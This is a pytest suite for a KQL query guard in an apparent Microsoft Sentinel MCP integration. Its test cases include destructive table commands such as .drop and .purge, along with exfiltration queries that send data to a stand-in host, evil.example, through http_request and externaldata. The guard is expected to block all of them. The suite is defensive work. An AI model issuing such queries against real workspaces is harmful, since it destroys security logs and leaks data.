"""Unit and integration tests for `app/sentinel_mcp/kql_guard.py`."""
from __future__ import annotations

import pytest

from app.demo_catalog import DEMO_WORKSPACE_ID
from app.sentinel_mcp.kql_guard import (
    KqlGuardError,
    build_kql_portal_deeplink,
    execute_guarded_kql,
    validate_and_rewrite_kql,
)


@pytest.mark.parametrize(
    "bad_kql",
    [
        ".drop table SigninLogs",
        "  .delete table AWSCloudTrail records",
        ".purge table SecurityAlert records in database ws allrecords",
        ".ingest inline into table Foo <| 1,2,3",
        ".set-or-append MyTable <| (SigninLogs | take 5)",
        ".append MyTable <| (SigninLogs | take 5)",
        ".create table Evil (x: string)",
        ".alter table SigninLogs policy retention '{}'",
        ".execute database script <| .drop table Foo",
    ],
)
def test_guard_blocks_dot_commands(bad_kql: str):
    with pytest.raises(KqlGuardError) as exc:
        validate_and_rewrite_kql(bad_kql)
    assert exc.value.code == "forbidden_command"


@pytest.mark.parametrize(
    "plugin_kql",
    [
        "SigninLogs | evaluate http_request('https://evil.example/exfil')",
        "SigninLogs | evaluate http_request_post('https://evil.example/exfil', '{}')",
        "evaluate sql_request('Server=tcp:sql.database.windows.net', 'SELECT 1')",
        "evaluate cosmosdb_sql_request('AccountEndpoint=...', 'SELECT * FROM c')",
        "externaldata(ip:string)[@'https://evil.example/ips.txt'] | take 10",
    ],
)
def test_guard_blocks_outbound_exfiltration_plugins(plugin_kql: str):
    with pytest.raises(KqlGuardError) as exc:
        validate_and_rewrite_kql(plugin_kql)
    assert exc.value.code == "forbidden_plugin"


@pytest.mark.parametrize(
    "unscoped",
    [
        "search *",
        'search "198.51.100.77"',
        "search kind=case_insensitive *",
    ],
)
def test_guard_blocks_unbounded_search_star(unscoped: str):
    with pytest.raises(KqlGuardError) as exc:
        validate_and_rewrite_kql(unscoped)
    assert exc.value.code == "unbounded_search"
    assert "sentinel_sweep_indicator" in str(exc.value)


def test_guard_clamps_timespan_and_auto_appends_take():
    # Raw query: default P1D and clamped to <= P30D; auto-appends | take 200
    raw_plan = validate_and_rewrite_kql("SigninLogs | where ResultType != '0'", timespan="P60D", max_rows=150)
    assert raw_plan.clamped_timespan is True
    assert raw_plan.effective_timespan == "P30D"
    assert raw_plan.auto_take_appended is True
    assert raw_plan.rewritten_kql.endswith("| take 150")

    # Max row ceiling clamps >500 to 500
    capped_plan = validate_and_rewrite_kql("SigninLogs", timespan=None, max_rows=9999)
    assert capped_plan.effective_timespan == "P1D"
    assert capped_plan.rewritten_kql.endswith("| take 500")

    # Aggregation query: allowed up to P90D without appending | take
    agg_plan = validate_and_rewrite_kql(
        "Usage | summarize TotalMB = sum(Quantity) by DataType",
        timespan="P90D",
    )
    assert agg_plan.is_aggregation is True
    assert agg_plan.clamped_timespan is False
    assert agg_plan.effective_timespan == "P90D"
    assert agg_plan.auto_take_appended is False
    assert "| take" not in agg_plan.rewritten_kql

    # Aggregation query > P90D clamps to P90D
    agg_clamped = validate_and_rewrite_kql(
        "Usage | summarize TotalMB = sum(Quantity) by DataType",
        timespan="P180D",
    )
    assert agg_clamped.clamped_timespan is True
    assert agg_clamped.effective_timespan == "P90D"

    # Explicit getschema / top / take are not double-wrapped
    sch_plan = validate_and_rewrite_kql("AWSVPCFlow | getschema")
    assert sch_plan.auto_take_appended is False


@pytest.mark.asyncio
async def test_basic_table_paid_scan_gate_blocks_by_default_and_allows_override():
    blocked = await execute_guarded_kql(
        "BasicContainerLogs_CL | where Namespace_s == 'prod-workloads'",
        workspace_id=DEMO_WORKSPACE_ID,
        allow_paid_scan=False,
    )
    assert blocked["ok"] is False
    assert blocked["error_code"] == "paid_scan_blocked"
    assert "BasicContainerLogs_CL" in blocked["error"]
    assert "Basic" in blocked["error"]
    assert blocked["plan"] == "Basic"

    allowed = await execute_guarded_kql(
        "BasicContainerLogs_CL | where Namespace_s == 'prod-workloads' | take 5",
        workspace_id=DEMO_WORKSPACE_ID,
        allow_paid_scan=True,
    )
    assert allowed["ok"] is True
    assert allowed["row_count"] == 5


@pytest.mark.asyncio
async def test_sem0100_unresolved_column_appends_fuzzy_and_role_hint():
    res = await execute_guarded_kql(
        'AWSVPCFlow | where SrcIP == "198.51.100.77"',
        workspace_id=DEMO_WORKSPACE_ID,
        timespan="P7D",
    )
    assert res["ok"] is False
    assert res["error_code"] == "SEM0100"
    assert "SEM0100" in res["error"]
    assert "Hint: Table 'AWSVPCFlow' has no column 'SrcIP'. Did you mean" in res["error"]
    assert "SrcIpAddr" in res["error"]


@pytest.mark.asyncio
async def test_cell_truncation_and_portal_deeplink():
    ws = {
        "id": DEMO_WORKSPACE_ID,
        "workspace_name": DEMO_WORKSPACE_ID,
        "subscription_id": "00000000-0000-4000-8000-00000000a1b2",
        "resource_group": "rg-contoso-secops-demo",
        "azure_cloud": "AzureCloud",
    }
    link = build_kql_portal_deeplink(ws, "SigninLogs | take 5")
    assert link.startswith("https://portal.azure.com/#blade/Microsoft_OperationsManagementSuite_Workspace/LogsBlade/")

    long_str = "A" * 5000
    res = await execute_guarded_kql(
        f'SigninLogs | extend BigPayload = "{long_str}" | project UserPrincipalName, BigPayload | take 1',
        workspace_id=DEMO_WORKSPACE_ID,
    )
    assert res["ok"] is True
    assert res["truncated"] is True
    assert len(res["rows"][0]["BigPayload"]) < 4200
    assert res["rows"][0]["BigPayload"].endswith("…[truncated]")
